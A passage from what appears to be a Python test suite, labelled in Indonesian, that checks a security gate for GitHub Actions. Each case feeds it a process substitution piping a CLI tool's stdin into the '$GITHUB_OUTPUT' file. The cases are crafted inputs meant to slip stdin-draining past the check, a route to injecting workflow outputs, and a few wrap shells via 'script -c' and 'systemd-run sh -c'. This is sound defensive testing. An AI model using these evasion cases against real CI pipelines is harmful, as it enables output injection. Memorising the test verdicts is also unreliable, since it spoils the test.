                        '> >(tsv-summarize --count -G1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -G merekat huruf besar sah: penguras - gerbang gagal (Audit 2397)', False)

    skenario_substitusi(tmp, 'sub1495',
                        '> >(tsv-summarize --count -r -1x; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -r -1x termakan sebagai nilai (alat jalan): gerbang menolak (Audit 2560, koreksi model 2398)', False)

    skenario_substitusi(tmp, 'sub1496',
                        '> >(csvclean --enable-all-checks=x; cat >> "$GITHUB_OUTPUT")',
                        'csvclean pengaktif ber-= untuk store_true: ditolak - gerbang lolos (Audit 2399)', True)

    skenario_substitusi(tmp, 'sub1497',
                        '> >(csvclean -a --label berkas.csv; cat >> "$GITHUB_OUTPUT")',
                        'csvclean --label menelan nama berkas: tanpa operand, penguras - gerbang gagal (Audit 2400)', False)

    skenario_substitusi(tmp, 'sub1498',
                        '> >(tsv-append -s -V; cat >> "$GITHUB_OUTPUT")',
                        'tsv-append -V jadi nilai -s: bukan version, penguras - gerbang gagal (Audit 2401)', False)

    skenario_substitusi(tmp, 'sub1499',
                        '> >(tsv-summarize --count -r -1e-5; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -r eksponen bertanda sah: penguras - gerbang gagal (Audit 2402)', False)

    skenario_substitusi(tmp, 'sub1500',
                        '> >(csvlook --n x; cat >> "$GITHUB_OUTPUT")',
                        'csvlook --n ambigu vs opsi bool: galat - gerbang lolos (Audit 2403)', True)

    skenario_substitusi(tmp, 'sub1501',
                        '> >(csvclean -a --remove-empty-columns; cat >> "$GITHUB_OUTPUT")',
                        'csvclean pengaktif hantu: tak dikenal - gerbang lolos (Audit 2404)', True)

    skenario_substitusi(tmp, 'sub1502',
                        '> >(csvclean --enable-all; cat >> "$GITHUB_OUTPUT")',
                        'csvclean singkatan pengaktif unik: penguras - gerbang gagal (Audit 2405)', False)

    skenario_substitusi(tmp, 'sub1503',
                        '> >(csvgrep --col 1 --reg x; cat >> "$GITHUB_OUTPUT")',
                        'csvgrep singkatan -c/-r unik: penguras - gerbang gagal (Audit 2405)', False)

    skenario_substitusi(tmp, 'sub1504',
                        '> >(tsv-select --HELP -f 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select --HELP informasional: berhenti - gerbang lolos (Audit 2406)', True)

    skenario_substitusi(tmp, 'sub1505',
                        '> >(csvsql --engine-opt a b -; cat >> "$GITHUB_OUTPUT")',
                        'csvsql singkatan engine-option di saringan: penguras - gerbang gagal (Audit 2407)', False)

    skenario_substitusi(tmp, 'sub1506',
                        '> >(csvlook --enc --verbose; cat >> "$GITHUB_OUTPUT")',
                        'csvlook singkatan bernilai menggantung: galat - gerbang lolos (Audit 2408)', True)

    skenario_substitusi(tmp, 'sub1507',
                        '> >(csvclean -a --null-v x; cat >> "$GITHUB_OUTPUT")',
                        'csvclean singkatan nama terlarang: tak dikenal - gerbang lolos (Audit 2409)', True)

    skenario_substitusi(tmp, 'sub1508',
                        '> >(csvsql --d -; cat >> "$GITHUB_OUTPUT")',
                        'csvsql awalan ambigu: galat - gerbang lolos (Audit 2410)', True)

    skenario_substitusi(tmp, 'sub1509',
                        '> >(csvlook -12; cat >> "$GITHUB_OUTPUT")',
                        'csvlook angka negatif operand berkas: tak menguras - gerbang lolos (Audit 2411)', True)

    skenario_substitusi(tmp, 'sub1510',
                        '> >(tsv-append --SOURCE-HEADER -V; cat >> "$GITHUB_OUTPUT")',
                        'tsv-append opsi huruf besar + -V nilai: penguras - gerbang gagal (Audit 2412)', False)

    skenario_substitusi(tmp, 'sub1511',
                        '> >(tsv-filter --label -V --eq 1:2; cat >> "$GITHUB_OUTPUT")',
                        'tsv-filter inorder: -V batas opsi, berhenti - gerbang lolos (Audit 2413)', True)

    skenario_substitusi(tmp, 'sub1512',
                        '> >(tsv-select --help-verbose -f 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select --help-verbose informasional: berhenti - gerbang lolos (Audit 2414)', True)

    skenario_substitusi(tmp, 'sub1513',
                        '> >(tsv-summarize --count -r -1i; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -r sufiks imajiner sah: penguras - gerbang gagal (Audit 2415)', False)

    skenario_substitusi(tmp, 'sub1514',
                        '> >(tsv-summarize --count -r -.5; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -r -.5 termakan sebagai nilai (alat jalan): gerbang menolak (Audit 2560, koreksi model 2415)', False)

    skenario_substitusi(tmp, 'sub1515',
                        '> >(csvlook --no; cat >> "$GITHUB_OUTPUT")',
                        'csvlook --no ambigu bool: galat - gerbang lolos (Audit 2416)', True)

    skenario_substitusi(tmp, 'sub1516',
                        '> >(csvclean -a --h; cat >> "$GITHUB_OUTPUT")',
                        'csvclean --h ambigu help/header: galat - gerbang lolos (Audit 2417)', True)

    skenario_substitusi(tmp, 'sub1517',
                        '> >(csvlook --null x berkas.csv; cat >> "$GITHUB_OUTPUT")',
                        'csvlook --null singkatan pendek sah: penguras - gerbang gagal (Audit 2418)', False)

    skenario_substitusi(tmp, 'sub1518',
                        '> >(csvsql --execution-option a b -; cat >> "$GITHUB_OUTPUT")',
                        'csvsql --execution-option tak ada: galat - gerbang lolos (Audit 2418)', True)

    skenario_substitusi(tmp, 'sub1519',
                        '> >(csvlook --sk 1; cat >> "$GITHUB_OUTPUT")',
                        'csvlook --sk ambigu skip-lines/skipinitialspace: galat - gerbang lolos (Audit 2419)', True)

    skenario_substitusi(tmp, 'sub1520',
                        '> >(qsv count -12; cat >> "$GITHUB_OUTPUT")',
                        'qsv count flag angka tak dikenal docopt: galat - gerbang lolos (Audit 2420)', True)

    skenario_substitusi(tmp, 'sub1521',
                        '> >(jq -12 data.json; cat >> "$GITHUB_OUTPUT")',
                        'jq filter angka + berkas: membaca berkas - gerbang lolos (Audit 2421)', True)

    skenario_substitusi(tmp, 'sub1522',
                        '> >(csvpy skrip.py --l en_US; cat >> "$GITHUB_OUTPUT")',
                        'csvpy --l unik ke --locale: konsol menguras - gerbang gagal (Audit 2422)', False)

    skenario_substitusi(tmp, 'sub1523',
                        '> >(csvpy skrip.py --linenumbers; cat >> "$GITHUB_OUTPUT")',
                        'csvpy --linenumbers tercabut: tak dikenal - gerbang lolos (Audit 2422)', True)

    skenario_substitusi(tmp, 'sub1524',
                        '> >(tsv-select -f 1 --help=x; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select --help=x galat getopt: berhenti - gerbang lolos (Audit 2423)', True)

    skenario_substitusi(tmp, 'sub1525',
                        '> >(tsv-select -f 1 --version=false; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select --version=false berjalan normal: penguras - gerbang gagal (Audit 2423)', False)

    skenario_substitusi(tmp, 'sub1526',
                        '> >(qsv stats -12; cat >> "$GITHUB_OUTPUT")',
                        'qsv stats flag angka tak dikenal docopt: galat - gerbang lolos (Audit 2424)', True)

    skenario_substitusi(tmp, 'sub1527',
                        '> >(xsv stats -12; cat >> "$GITHUB_OUTPUT")',
                        'xsv stats flag angka tak dikenal docopt: galat - gerbang lolos (Audit 2424)', True)

    skenario_substitusi(tmp, 'sub1528',
                        '> >(in2csv -f csv --no; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --no ambigu bool: galat - gerbang lolos (Audit 2425)', True)

    skenario_substitusi(tmp, 'sub1529',
                        '> >(in2csv -f csv --h; cat >> "$GITHUB_OUTPUT")',
                        'in2csv --h cetak bantuan: berhenti - gerbang lolos (Audit 2425)', True)

    skenario_substitusi(tmp, 'sub1530',
                        '> >(csvlook --tabs=x; cat >> "$GITHUB_OUTPUT")',
                        'csvlook bool ber-= ditolak argparse: galat - gerbang lolos (Audit 2426)', True)

    skenario_substitusi(tmp, 'sub1531',
                        '> >(csvpy -- --zero; cat >> "$GITHUB_OUTPUT")',
                        'csvpy berkas bernama --zero sesudah --: konsol menguras - gerbang gagal (Audit 2427)', False)

    skenario_substitusi(tmp, 'sub1532',
                        '> >(tsv-select --version=False -f 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select =False tak peka huruf Phobos: berjalan, penguras - gerbang gagal (Audit 2428)', False)

    skenario_substitusi(tmp, 'sub1533',
                        '> >(qsv extsort -12; cat >> "$GITHUB_OUTPUT")',
                        'qsv extsort flag angka docopt: galat - gerbang lolos (Audit 2429)', True)

    skenario_substitusi(tmp, 'sub1534',
                        '> >(xsv search berkas.csv -12; cat >> "$GITHUB_OUTPUT")',
                        'xsv search beroperand flag angka docopt: galat - gerbang lolos (Audit 2429)', True)

    skenario_substitusi(tmp, 'sub1535',
                        '> >(in2csv -f csv -- -; cat >> "$GITHUB_OUTPUT")',
                        'in2csv pemisah -- lalu -: membaca stdin - gerbang gagal (Audit 2430)', False)

    skenario_substitusi(tmp, 'sub1536',
                        '> >(csvsql --query \'select 1\' -- -; cat >> "$GITHUB_OUTPUT")',
                        'csvsql pemisah -- tak ditelan penjaga: membaca stdin - gerbang gagal (Audit 2430)', False)

    skenario_substitusi(tmp, 'sub1537',
                        '> >(in2csv -f xyz; cat >> "$GITHUB_OUTPUT")',
                        'in2csv format tak dikenal tanpa operand: galat - gerbang lolos (Audit 2431)', True)

    skenario_substitusi(tmp, 'sub1539',
                        '> >(csvlook -t=x; cat >> "$GITHUB_OUTPUT")',
                        'csvlook bool pendek ber-=: galat argparse - gerbang lolos (Audit 2432)', True)

    skenario_substitusi(tmp, 'sub1540',
                        '> >(csvstat --csv=x; cat >> "$GITHUB_OUTPUT")',
                        'csvstat bool khas ber-=: galat argparse - gerbang lolos (Audit 2433)', True)

    skenario_substitusi(tmp, 'sub1541',
                        '> >(csvjson --stream=x; cat >> "$GITHUB_OUTPUT")',
                        'csvjson bool khas ber-=: galat argparse - gerbang lolos (Audit 2433)', True)

    skenario_substitusi(tmp, 'sub1542',
                        '> >(qsv describegpt -12; cat >> "$GITHUB_OUTPUT")',
                        'qsv describegpt flag angka docopt: galat - gerbang lolos (Audit 2434)', True)

    skenario_substitusi(tmp, 'sub1543',
                        '> >(qsv geocode suggest kolom -12; cat >> "$GITHUB_OUTPUT")',
                        'qsv geocode beroperand flag angka docopt: galat - gerbang lolos (Audit 2434)', True)

    skenario_substitusi(tmp, 'sub1544',
                        '> >(yq -12 data.json; cat >> "$GITHUB_OUTPUT")',
                        'yq flag angka: galat urai - gerbang lolos (Audit 2435)', True)

    skenario_substitusi(tmp, 'sub1545',
                        '> >(fq -12 data.json; cat >> "$GITHUB_OUTPUT")',
                        'fq ekspresi angka pada berkas: stdin tak dibaca - gerbang lolos (Audit 2435)', True)

    skenario_substitusi(tmp, 'sub1546',
                        '> >(csvlook -Z; cat >> "$GITHUB_OUTPUT")',
                        'csvlook huruf pendek asing: galat argparse - gerbang lolos (Audit 2436)', True)

    skenario_substitusi(tmp, 'sub1547',
                        '> >(csvlook -lt=x; cat >> "$GITHUB_OUTPUT")',
                        'csvlook bundel pendek ber-=: galat argparse - gerbang lolos (Audit 2437)', True)

    skenario_substitusi(tmp, 'sub1548',
                        '> >(in2csv --na -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv singkatan --na pada format non-Excel: galat - gerbang lolos (Audit 2438)', True)

    skenario_substitusi(tmp, 'sub1549',
                        '> >(csvsql --insert -; cat >> "$GITHUB_OUTPUT")',
                        'csvsql --insert tanpa --db/--query: galat - gerbang lolos (Audit 2439)', True)

    skenario_substitusi(tmp, 'sub1550',
                        '> >(csvsql --no-create --query \'select 1\'; cat >> "$GITHUB_OUTPUT")',
                        'csvsql turunan insert tersirat dari query: membaca stdin - gerbang gagal (Audit 2439)', False)

    skenario_substitusi(tmp, 'sub1551',
                        '> >(csvlook -d=; cat >> "$GITHUB_OUTPUT")',
                        'csvlook nilai kosong merekat: membaca stdin - gerbang gagal (Audit 2440)', False)

    skenario_substitusi(tmp, 'sub1552',
                        '> >(yq -- -12; cat >> "$GITHUB_OUTPUT")',
                        'yq ekspresi angka sesudah --: membaca stdin - gerbang gagal (Audit 2441)', False)

    skenario_substitusi(tmp, 'sub1553',
                        '> >(csvcut -I -c 1; cat >> "$GITHUB_OUTPUT")',
                        'csvcut -I bukan benderanya: galat argparse - gerbang lolos (Audit 2442)', True)

    skenario_substitusi(tmp, 'sub1554',
                        '> >(csvsql --ins -; cat >> "$GITHUB_OUTPUT")',
                        'csvsql singkatan --ins tanpa db/query: galat - gerbang lolos (Audit 2443)', True)

    skenario_substitusi(tmp, 'sub1555',
                        '> >(csvsql --que \'select 1\' --no-create; cat >> "$GITHUB_OUTPUT")',
                        'csvsql singkatan --que memicu insert tersirat: membaca stdin - gerbang gagal (Audit 2443)', False)

    skenario_substitusi(tmp, 'sub1556',
                        '> >(csvlook -lh; cat >> "$GITHUB_OUTPUT")',
                        'csvlook bundel memuat -h: bantuan tercetak - gerbang lolos (Audit 2444)', True)

    skenario_substitusi(tmp, 'sub1557',
                        '> >(in2csv -lv -f csv; cat >> "$GITHUB_OUTPUT")',
                        'in2csv bundel bool sah -lv: membaca stdin - gerbang gagal (Audit 2445)', False)

    skenario_substitusi(tmp, 'sub1558',
                        '> >(csvlook -K=; cat >> "$GITHUB_OUTPUT")',
                        'csvlook nilai kosong merekat bukan -d: galat - gerbang lolos (Audit 2446)', True)

    skenario_substitusi(tmp, 'sub1559',
                        '> >(yq -- -12 data.yaml; cat >> "$GITHUB_OUTPUT")',
                        'yq angka sesudah -- bersama berkas: nama berkas - gerbang lolos (Audit 2447)', True)

    skenario_substitusi(tmp, 'sub1560',
                        '> >(csvsql --dial=sqlite --db sqlite://; cat >> "$GITHUB_OUTPUT")',
                        'csvsql singkatan dialek ber-= dengan db: galat pendamping - gerbang lolos (Audit 2448)', True)

    skenario_substitusi(tmp, 'sub1561',
                        '> >(xsv cat rows -h; cat >> "$GITHUB_OUTPUT")',
                        'xsv informasional pendek -h: usage tercetak - gerbang lolos (Audit 2449)', True)

    skenario_substitusi(tmp, 'sub1562',
                        '> >(qsv select 1 -V; cat >> "$GITHUB_OUTPUT")',
                        'qsv informasional pendek -V: galat docopt - gerbang lolos (Audit 2450)', True)

    skenario_substitusi(tmp, 'sub1563',
                        '> >(head -h; cat >> "$GITHUB_OUTPUT")',
                        'head -h tak sah: berhenti galat - gerbang lolos (Audit 2451)', True)

    skenario_substitusi(tmp, 'sub1564',
                        '> >(jq --help; cat >> "$GITHUB_OUTPUT")',
                        'jq informasional di keluarga skrip: bantuan tercetak - gerbang lolos (Audit 2452)', True)

    skenario_substitusi(tmp, 'sub1565',
                        '> >(grep --help pola; cat >> "$GITHUB_OUTPUT")',
                        'grep informasional panjang: bantuan tercetak - gerbang lolos (Audit 2452)', True)

    skenario_substitusi(tmp, 'sub1566',
                        '> >(qsv fetch --url-template -h; cat >> "$GITHUB_OUTPUT")',
                        'qsv -h nilai opsi khas docopt: template terbaca - gerbang menolak (Audit 2453)', False)

    skenario_substitusi(tmp, 'sub1567',
                        '> >(jq --arg x --help .; cat >> "$GITHUB_OUTPUT")',
                        'jq --arg dua token: --help adalah nilai - gerbang menolak (Audit 2454)', False)

    skenario_substitusi(tmp, 'sub1568',
                        '> >(grep --label --help pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --label: --help adalah label - gerbang menolak (Audit 2454)', False)

    skenario_substitusi(tmp, 'sub1569',
                        '> >(qsv sort -N -h; cat >> "$GITHUB_OUTPUT")',
                        'qsv sort -N bool: -h bantuan terpintas - gerbang lolos (Audit 2455)', True)

    skenario_substitusi(tmp, 'sub1570',
                        '> >(qsv select --url-template -h 1; cat >> "$GITHUB_OUTPUT")',
                        'qsv opsi asing subperintah: galat docopt - gerbang lolos (Audit 2456)', True)

    skenario_substitusi(tmp, 'sub1571',
                        '> >(awk -v --help \'{print}\'; cat >> "$GITHUB_OUTPUT")',
                        'awk -v nilai informasional: galat penugasan - gerbang lolos (Audit 2457)', True)

    skenario_substitusi(tmp, 'sub1572',
                        '> >(rg --glob --help; cat >> "$GITHUB_OUTPUT")',
                        'rg glob menelan pola: kelaparan pola - gerbang lolos (Audit 2458)', True)

    skenario_substitusi(tmp, 'sub1573',
                        '> >(grep --regex --help; cat >> "$GITHUB_OUTPUT")',
                        'grep --regex singkatan getopt: pola informasional - gerbang menolak (Audit 2459)', False)

    skenario_substitusi(tmp, 'sub1574',
                        '> >(grep --exclude --help pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --exclude: --help adalah nilai saring - gerbang menolak (Audit 2460)', False)

    skenario_substitusi(tmp, 'sub1575',
                        '> >(grep -e; cat >> "$GITHUB_OUTPUT")',
                        'grep -e menggantung: argumen hilang - gerbang lolos (Audit 2461)', True)

    skenario_substitusi(tmp, 'sub1576',
                        '> >(qsv count -d -h; cat >> "$GITHUB_OUTPUT")',
                        'qsv count -d: -h nilai delimiter - gerbang menolak (Audit 2462)', False)

    skenario_substitusi(tmp, 'sub1577',
                        '> >(qsv frequency --pct-nulls -h; cat >> "$GITHUB_OUTPUT")',
                        'qsv frequency --pct-nulls bool: bantuan terpintas - gerbang lolos (Audit 2463)', True)

    skenario_substitusi(tmp, 'sub1578',
                        '> >(qsv describegpt --limit -h; cat >> "$GITHUB_OUTPUT")',
                        'qsv describegpt --limit asing: galat docopt - gerbang lolos (Audit 2464)', True)

    skenario_substitusi(tmp, 'sub1579',
                        '> >(jq --arg x --help; cat >> "$GITHUB_OUTPUT")',
                        'jq tanpa filter: filter implisit titik tetap menguras - gerbang menolak (Audit 2465)', False)

    skenario_substitusi(tmp, 'sub1580',
                        '> >(fq --arg x --help .; cat >> "$GITHUB_OUTPUT")',
                        'fq --arg dua token: --help adalah nilai - gerbang menolak (Audit 2466)', False)

    skenario_substitusi(tmp, 'sub1581',
                        '> >(qsv select -f -h 1; cat >> "$GITHUB_OUTPUT")',
                        'qsv select -f asing: galat docopt - gerbang lolos (Audit 2467)', True)

    skenario_substitusi(tmp, 'sub1582',
                        '> >(fq --slurpfile x --help .; cat >> "$GITHUB_OUTPUT")',
                        'fq --slurpfile tak dikenal fq: alat berhenti - gerbang lolos (Audit 2468)', True)

    skenario_substitusi(tmp, 'sub1583',
                        '> >(fq --arg x --help; cat >> "$GITHUB_OUTPUT")',
                        'fq tanpa filter: filter implisit titik tetap menguras - gerbang menolak (Audit 2469)', False)

    skenario_substitusi(tmp, 'sub1584',
                        '> >(qsv datefmt -f -h Kolom; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt -f asing: galat docopt - gerbang lolos (Audit 2470)', True)

    skenario_substitusi(tmp, 'sub3221',
                        '> >(qsv datefmt -f %Y --formatstr %m col; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt -f asing (bukan alias --formatstr): galat docopt - gerbang lolos (Audit 3221)', True)

    skenario_substitusi(tmp, 'sub3221b',
                        '> >(qsv datefmt -f %Y col; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt -f asing: galat docopt - gerbang lolos (Audit 3221)', True)

    skenario_substitusi(tmp, 'sub3221c',
                        '> >(qsv datefmt -f%Y col; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt -f%Y merekat: -f asing - gerbang lolos (Audit 3221)', True)

    skenario_substitusi(tmp, 'sub3221d',
                        '> >(qsv datefmt -nf col; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt -nf bundel: -f asing - gerbang lolos (Audit 3221)', True)

    skenario_substitusi(tmp, 'sub3221e',
                        '> >(qsv datefmt --formatstr -f col; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt --formatstr -f col: -f nilai formatstr - gerbang gagal (Audit 3221)', False)

    skenario_substitusi(tmp, 'sub3221f',
                        '> >(qsv datefmt --formatstr %Y col; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt --formatstr bentuk normal menguras: gerbang gagal (Audit 3221)', False)

    skenario_substitusi(tmp, 'sub3221g',
                        '> >(qsv datefmt --formatstr %Y --formatstr %m col; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt --formatstr ganda: duplikat docopt - gerbang lolos (Audit 3221)', True)

    skenario_substitusi(tmp, 'sub3221h',
                        '> >(qsv datefmt -o -f col; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt -o -f col: -f nilai -o - gerbang gagal (Audit 3221)', False)

    skenario_substitusi(tmp, 'sub1585',
                        '> >(qsv pseudo -f -h Nama; cat >> "$GITHUB_OUTPUT")',
                        'qsv pseudo -f asing: galat docopt - gerbang lolos (Audit 2471)', True)

    skenario_substitusi(tmp, 'sub1586',
                        '> >(fq --slurpfile x y .; cat >> "$GITHUB_OUTPUT")',
                        'fq --slurpfile hantu jq: alat galat - gerbang lolos (Audit 2472)', True)

    skenario_substitusi(tmp, 'sub1587',
                        '> >(fq --raw-file x y.txt .; cat >> "$GITHUB_OUTPUT")',
                        'fq --raw-file asli dua token: menguras - gerbang menolak (Audit 2473)', False)

    skenario_substitusi(tmp, 'sub1588',
                        '> >(yq --arg x .; cat >> "$GITHUB_OUTPUT")',
                        'yq --arg tak dikenal yq: alat berhenti - gerbang lolos (Audit 2474)', True)

    skenario_substitusi(tmp, 'sub1589',
                        '> >(yq -f extract; cat >> "$GITHUB_OUTPUT")',
                        'yq -f front-matter bernilai: menguras - gerbang menolak (Audit 2475)', False)

    skenario_substitusi(tmp, 'sub1590',
                        '> >(jq -e --help; cat >> "$GITHUB_OUTPUT")',
                        'jq -e bool exit-status: bantuan terpintas - gerbang lolos (Audit 2476)', True)

    skenario_substitusi(tmp, 'sub1591',
                        '> >(tsv-sample -p 0.1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-sample tanpa berkas: bawaan stdin - gerbang menolak (Audit 2477)', False)

    skenario_substitusi(tmp, 'sub1592',
                        '> >(fq --indent 2 .; cat >> "$GITHUB_OUTPUT")',
                        "fq --indent: opsi jq tak dikenal fq (biner 'no such argument') - gerbang lolos (Audit 2478)", True)

    skenario_substitusi(tmp, 'sub1593',
                        '> >(fq -V .; cat >> "$GITHUB_OUTPUT")',
                        'fq -V = --value-output bool, tetap membaca stdin - gerbang gagal (Audit 2479)', False)

    skenario_substitusi(tmp, 'sub1594',
                        '> >(yq --csv-separator , .; cat >> "$GITHUB_OUTPUT")',
                        'yq --csv-separator bernilai: tanpa operand berkas membaca stdin - gerbang gagal (Audit 2480)', False)

    skenario_substitusi(tmp, 'sub1595',
                        '> >(yq -p; cat >> "$GITHUB_OUTPUT")',
                        "yq -p menggantung: biner 'flag needs an argument' - gerbang lolos (Audit 2481)", True)

    skenario_substitusi(tmp, 'sub1596',
                        '> >(mawk -e --help; cat >> "$GITHUB_OUTPUT")',
                        'mawk tak punya -e sama sekali: galat opsi - gerbang lolos (Audit 2482)', True)

    skenario_substitusi(tmp, 'sub1597',
                        '> >(tsv-sample --SEED-VALUE 5; cat >> "$GITHUB_OUTPUT")',
                        'tsv-sample --seed-value pulau caseSensitive: varian huruf galat getopt - gerbang lolos (Audit 2483)', True)

    skenario_substitusi(tmp, 'sub1598',
                        '> >(tsv-pretty; cat >> "$GITHUB_OUTPUT")',
                        "tsv-pretty telanjang membaca stdin (bawaan ['-']) - gerbang gagal (Audit 2484)", False)

    skenario_substitusi(tmp, 'sub1599',
                        '> >(tsv-split -n 2; cat >> "$GITHUB_OUTPUT")',
                        'tsv-split masukan bawaan stdin - gerbang gagal (Audit 2485)', False)

    skenario_substitusi(tmp, 'sub1600',
                        '> >(csv2tsv; cat >> "$GITHUB_OUTPUT")',
                        'csv2tsv telanjang membaca stdin - gerbang gagal (Audit 2486)', False)

    skenario_substitusi(tmp, 'sub1601',
                        '> >(keep-header -- sort; cat >> "$GITHUB_OUTPUT")',
                        'keep-header tanpa berkas menyalurkan stdin ke perintah anak - gerbang gagal (Audit 2487)', False)

    skenario_substitusi(tmp, 'sub1602',
                        '> >(number-lines; cat >> "$GITHUB_OUTPUT")',
                        'number-lines telanjang membaca stdin - gerbang gagal (Audit 2488)', False)

    skenario_substitusi(tmp, 'sub1603',
                        '> >(tsv-sample -Hp 0.1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-sample -Hp: ekor sampah pada opsi bool H = ConvException, alat mati sebelum membaca - gerbang lolos (Audit 2490, mekanisme diperjelas Audit 2532)', True)

    skenario_substitusi(tmp, 'sub1604',
                        '> >(tsv-uniq -Hf 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-uniq -Hf: ekor sampah pada opsi bool H = ConvException, alat mati sebelum membaca - gerbang lolos (Audit 2490, mekanisme diperjelas Audit 2532)', True)

    skenario_substitusi(tmp, 'sub1605',
                        '> >(tsv-pretty -E -5; cat >> "$GITHUB_OUTPUT")',
                        'tsv-pretty -E bernilai menelan -5 sebagai nilai: membaca stdin - gerbang gagal (Audit 2491)', False)

    skenario_substitusi(tmp, 'sub1606',
                        '> >(keep-header -- -- sort; cat >> "$GITHUB_OUTPUT")',
                        "keep-header perintah anak '--': spawn gagal sebelum membaca - gerbang lolos (Audit 2492)", True)

    skenario_substitusi(tmp, 'sub1607',
                        '> >(fq --arg=x .; cat >> "$GITHUB_OUTPUT")',
                        "fq --arg bentuk = ditolak parser fq ('needs two argument') - gerbang lolos (Audit 2493)", True)

    skenario_substitusi(tmp, 'sub1608',
                        '> >(jq --indent=2 .; cat >> "$GITHUB_OUTPUT")',
                        "jq menolak semua --opsi=nilai ('Unknown option') - gerbang lolos (Audit 2494)", True)

    skenario_substitusi(tmp, 'sub1609',
                        '> >(yq --arg x; cat >> "$GITHUB_OUTPUT")',
                        "yq --arg nama hantu ('unknown flag') - gerbang lolos (Audit 2495)", True)

    skenario_substitusi(tmp, 'sub1610',
                        '> >(tsv-split -f 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-split -f hantu (sumber hanya k|key-fields): galat getopt - gerbang lolos (Audit 2496)', True)

    skenario_substitusi(tmp, 'sub1611',
                        '> >(tsv-pretty -D ,; cat >> "$GITHUB_OUTPUT")',
                        'tsv-pretty -D varian besar -d caseInsensitive: membaca stdin - gerbang gagal (Audit 2497)', False)

    skenario_substitusi(tmp, 'sub1612',
                        '> >(tsv-sample -Z; cat >> "$GITHUB_OUTPUT")',
                        'tsv-sample -Z tak dikenal: GetOptException - gerbang lolos (Audit 2498)', True)

    skenario_substitusi(tmp, 'sub1613',
                        '> >(csv2tsv --CSV-DELIM ,; cat >> "$GITHUB_OUTPUT")',
                        'csv2tsv --CSV-DELIM varian huruf (serba caseSensitive): galat - gerbang lolos (Audit 2498)', True)

    skenario_substitusi(tmp, 'sub1614',
                        '> >(csv2tsv -q x; cat >> "$GITHUB_OUTPUT")',
                        'csv2tsv -q/--quote bernilai menelan x: membaca stdin - gerbang gagal (Audit 2499)', False)

    skenario_substitusi(tmp, 'sub1615',
                        '> >(yq --lua-prefix --help \'.\'; cat >> "$GITHUB_OUTPUT")',
                        'yq --lua-prefix menelan --help sebagai nilai: membaca stdin - gerbang gagal (Audit 2500)', False)

    skenario_substitusi(tmp, 'sub1616',
                        '> >(keep-header -- > hasil.txt; cat >> "$GITHUB_OUTPUT")',
                        'keep-header redirect sesudah -- bukan perintah anak: spawn gagal - gerbang lolos (Audit 2501)', True)

    skenario_substitusi(tmp, 'sub1617',
                        '> >(script -q -c \'echo ok; cat\'; cat >> "$GITHUB_OUTPUT")',
                        "script -c segmen kedua menguras: 'cat' sesudah 'echo ok' di string -c: gerbang menolak (Audit 2516)", False)

    skenario_substitusi(tmp, 'sub1618',
                        '> >(systemd-run --pipe sh -c \'echo ok; cat\'; cat >> "$GITHUB_OUTPUT")',
                        'systemd-run anak sh -c segmen kedua menguras: gerbang menolak (Audit 2516)', False)

    skenario_substitusi(tmp, 'sub1619',
                        '> >(script -q -c \'echo ok; echo selesai\'; cat >> "$GITHUB_OUTPUT")',
                        'script -c dua segmen tak menguras: gerbang lolos (Audit 2516)', True)

    skenario_substitusi(tmp, 'sub1620',
                        '> >(csv2tsv --HELP-VERBOSE=false; cat >> "$GITHUB_OUTPUT")',
                        'csv2tsv --HELP-VERBOSE=false menguras (zona tak-peka Phobos): gerbang menolak (Audit 2529)', False)

    skenario_substitusi(tmp, 'sub1621',
                        '> >(tsv-summarize -Hfalse --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -Hfalse ekor literal bool = nilai opsi: gerbang menolak (Audit 2530)', False)

    skenario_substitusi(tmp, 'sub1622',
                        '> >(tsv-uniq --help-options=false; cat >> "$GITHUB_OUTPUT")',
                        'tsv-uniq --help-options nama hantu (alat mati): gerbang lolos (Audit 2531)', True)

    skenario_substitusi(tmp, 'sub1623',
                        '> >(csv2tsv --help-fields=false; cat >> "$GITHUB_OUTPUT")',
                        'csv2tsv --help-fields nama hantu (alat mati): gerbang lolos (Audit 2531)', True)

    skenario_substitusi(tmp, 'sub1624',
                        '> >(tsv-uniq -Hp; cat >> "$GITHUB_OUTPUT")',
                        'tsv-uniq -Hp ekor sampah opsi bool (alat mati): gerbang lolos (Audit 2532)', True)

    skenario_substitusi(tmp, 'sub1625',
                        '> >(tsv-uniq -HTrue; cat >> "$GITHUB_OUTPUT")',
                        'tsv-uniq -HTrue ekor bool dilipat huruf = nilai opsi: gerbang menolak (Audit 2543)', False)

    skenario_substitusi(tmp, 'sub1626',
                        '> >(csv2tsv -HTrue; cat >> "$GITHUB_OUTPUT")',
                        'csv2tsv -HTrue ekor bool dilipat huruf = nilai opsi: gerbang menolak (Audit 2543)', False)

    skenario_substitusi(tmp, 'sub1627',
                        '> >(tsv-summarize -HTrue --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -HTrue ekor bool dilipat = nilai opsi: gerbang menolak (Audit 2544)', False)

    skenario_substitusi(tmp, 'sub1628',
                        '> >(tsv-summarize -Wfalse --sum 1; cat >> "$GITHUB_OUTPUT")',
